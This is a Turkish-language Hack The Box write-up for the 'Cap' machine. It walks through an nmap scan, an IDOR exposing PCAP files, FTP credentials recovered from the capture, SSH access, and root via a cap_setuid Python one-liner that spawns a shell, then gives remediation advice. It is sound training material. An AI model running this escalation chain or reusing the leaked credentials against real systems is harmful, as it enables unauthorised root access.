
---
layout: default
title: "HTB - Cap"
---

# Hack The Box - Cap

| Özellik | Detay |
| :--- | :--- |
| **Platform** | Hack The Box |
| **İşletim Sistemi** | Linux |
| **Zorluk** | Easy |
| **Hedef IP** | 10.129.213.109 |
| **Odak Noktası** | IDOR, PCAP Analizi, Linux Capabilities |

---

## 1. Keşif ve Port Taraması

İlk olarak hedef sistemdeki açık portları ve çalışan servisleri belirlemek için Nmap taraması gerçekleştirildi.

```bash
nmap -sC -sV -p- --min-rate 5000 -oN nmap.txt 10.129.213.109
```

Tarama sonucunda üç açık port tespit edildi:

| Port | Servis |
| :--- | :--- |
| 21 | FTP |
| 22 | SSH |
| 80 | HTTP |

HTTP servisinin çalıştığı görülerek ilk olarak web uygulaması üzerinde keşif yapılmasına karar verildi.

## 2. Web Uygulaması İncelemesi ve IDOR

Web uygulaması incelenirken `/data/0` adresi keşfedildi. Bu endpoint üzerinden ağ trafiği kayıtlarına (PCAP) erişilebildiği görüldü.

URL içerisindeki kayıt numarası değiştirilerek farklı PCAP dosyalarına erişim sağlandı. Sunucu tarafında yeterli yetkilendirme kontrolü bulunmaması nedeniyle IDOR (Insecure Direct Object Reference) zafiyeti tespit edildi.

İndirilen PCAP dosyası Wireshark ile analiz edildi. FTP trafiği incelendiğinde kullanıcı adı ve parolanın açık metin olarak aktarıldığı görüldü.

```text
Username: nathan
Password: Buck3tH4TF0RM3!
```

FTP protokolünün varsayılan olarak şifreleme sağlamaması, kimlik bilgilerinin ağ trafiğinden elde edilmesine neden oldu.

## 3. İlk Erişim (Initial Access)

PCAP analizinden elde edilen kimlik bilgileri kullanılarak hedef sisteme SSH bağlantısı gerçekleştirildi.

```bash
ssh nathan@10.129.213.109
```

Bağlantının başarılı olmasıyla sisteme `nathan` kullanıcısı üzerinden erişim sağlandı.

Mevcut kullanıcı ve sistem bilgilerini kontrol etmek için aşağıdaki komutlar kullanıldı:

```bash
whoami
id
hostname
```

## 4. Kullanıcı Yetkisi (User Flag)

İlk erişimin ardından kullanıcı dizininde bulunan flag dosyası okundu:

```bash
cat user.txt
```

Böylece ilk erişim aşaması tamamlandı.

## 5. Yetki Yükseltme (Privilege Escalation)

Root yetkisine ulaşmak için sistemdeki Linux Capabilities değerleri kontrol edildi.

```bash
getcap -r / 2>/dev/null
```

Komut çıktısında dikkat çeken dosya ve yetenekler şunlardı:

```text
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

Burada özellikle `cap_setuid` yeteneği önemliydi.

Linux Capabilities, geleneksel root yetkilerini daha küçük ve belirli ayrıcalıklara böler. `cap_setuid` yeteneği, bir işlemin kullanıcı kimliğini değiştirmesine izin verir.

Python yorumlayıcısına bu yeteneğin atanmış olması, root yetkisine geçiş için kullanılabilecek bir yanlış yapılandırmaydı.

Aşağıdaki komutla işlem kimliği root olarak değiştirildi ve yeni bir shell başlatıldı:

```bash
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

Elde edilen yetki aşağıdaki komutla doğrulandı:

```bash
id
```

## 6. Root Yetkisi (Root Flag)

Root erişimi elde edildikten sonra son flag dosyası okundu:

```bash
cat /root/root.txt
```

Böylece makinenin çözümü tamamlandı.

## 7. Saldırı Zinciri (Attack Chain)

| Aşama | Kullanılan Teknik |
| :--- | :--- |
| Keşif | Nmap port ve servis taraması |
| Web İncelemesi | HTTP endpoint keşfi |
| Zafiyet Tespiti | IDOR |
| Bilgi Sızdırma | PCAP üzerinden FTP kimlik bilgilerinin elde edilmesi |
| İlk Erişim | SSH ile `nathan` kullanıcısına erişim |
| Yetki Yükseltme | Linux Capabilities yanlış yapılandırması |
| Root Erişimi | Python `cap_setuid` yeteneğinin kötüye kullanılması |

## 8. Güvenlik Önerileri ve Çözüm Yolları (Remediation)

### IDOR Zafiyetine Karşı Önlemler

- Her istekte kullanıcının ilgili kaynağa erişim yetkisi sunucu tarafında doğrulanmalıdır.
- Kullanıcıların yalnızca kendi yetkileri dahilindeki verilere erişmesi sağlanmalıdır.
- Nesne kimliklerini tahmin etmeyi zorlaştırmak tek başına yeterli değildir; erişim kontrolü uygulanmalıdır.
- Yetkisiz erişim denemeleri loglanmalı ve izlenmelidir.

### Kimlik Bilgilerinin Korunması

- FTP gibi şifrelenmemiş protokoller yerine SFTP veya SSH kullanılmalıdır.
- Kimlik bilgileri aktarım sırasında güvenli protokollerle korunmalıdır.
- PCAP dosyalarına erişim sınırlandırılmalı ve hassas veriler güvenli şekilde saklanmalıdır.
- Açığa çıkan parolalar değiştirilmeli ve başka sistemlerde tekrar kullanılıp kullanılmadığı kontrol edilmelidir.

### Linux Capabilities Güvenliği

- Sistemdeki dosyalara atanmış yetenekler düzenli olarak denetlenmelidir.
- Gereksiz `cap_setuid` gibi ayrıcalıklar kaldırılmalıdır.
- Uygulamalara yalnızca ihtiyaç duydukları minimum yetkiler verilmelidir.
- Ayrıcalıklı dosyalar ve beklenmeyen yetki değişiklikleri düzenli olarak kontrol edilmelidir.

### İzleme ve Loglama

- Yetkisiz nesne erişimi girişimleri izlenmelidir.
- Güvensiz protokol kullanımları tespit edilmelidir.
- Beklenmeyen kullanıcı kimliği değişiklikleri ve ayrıcalık yükseltme davranışları loglanmalıdır.

## 9. Öğrenilenler (Key Takeaways)

Bu makinede üç önemli konuda pratik kazanıldı:

- **IDOR:** URL içerisindeki nesne tanımlayıcısının değiştirilmesiyle yetkisiz verilere erişilebildiği gözlemlendi.
- **PCAP Analizi:** Wireshark kullanılarak ağ trafiği incelendi ve FTP üzerinden gönderilen kimlik bilgileri tespit edildi.
- **Linux Capabilities:** `getcap` komutuyla ayrıcalıklı dosyalar belirlendi ve `cap_setuid` yanlış yapılandırması kullanılarak root erişimi elde edildi.

---

<a href="{{ '/' | relative_url }}">← Ana Sayfaya Dön</a>
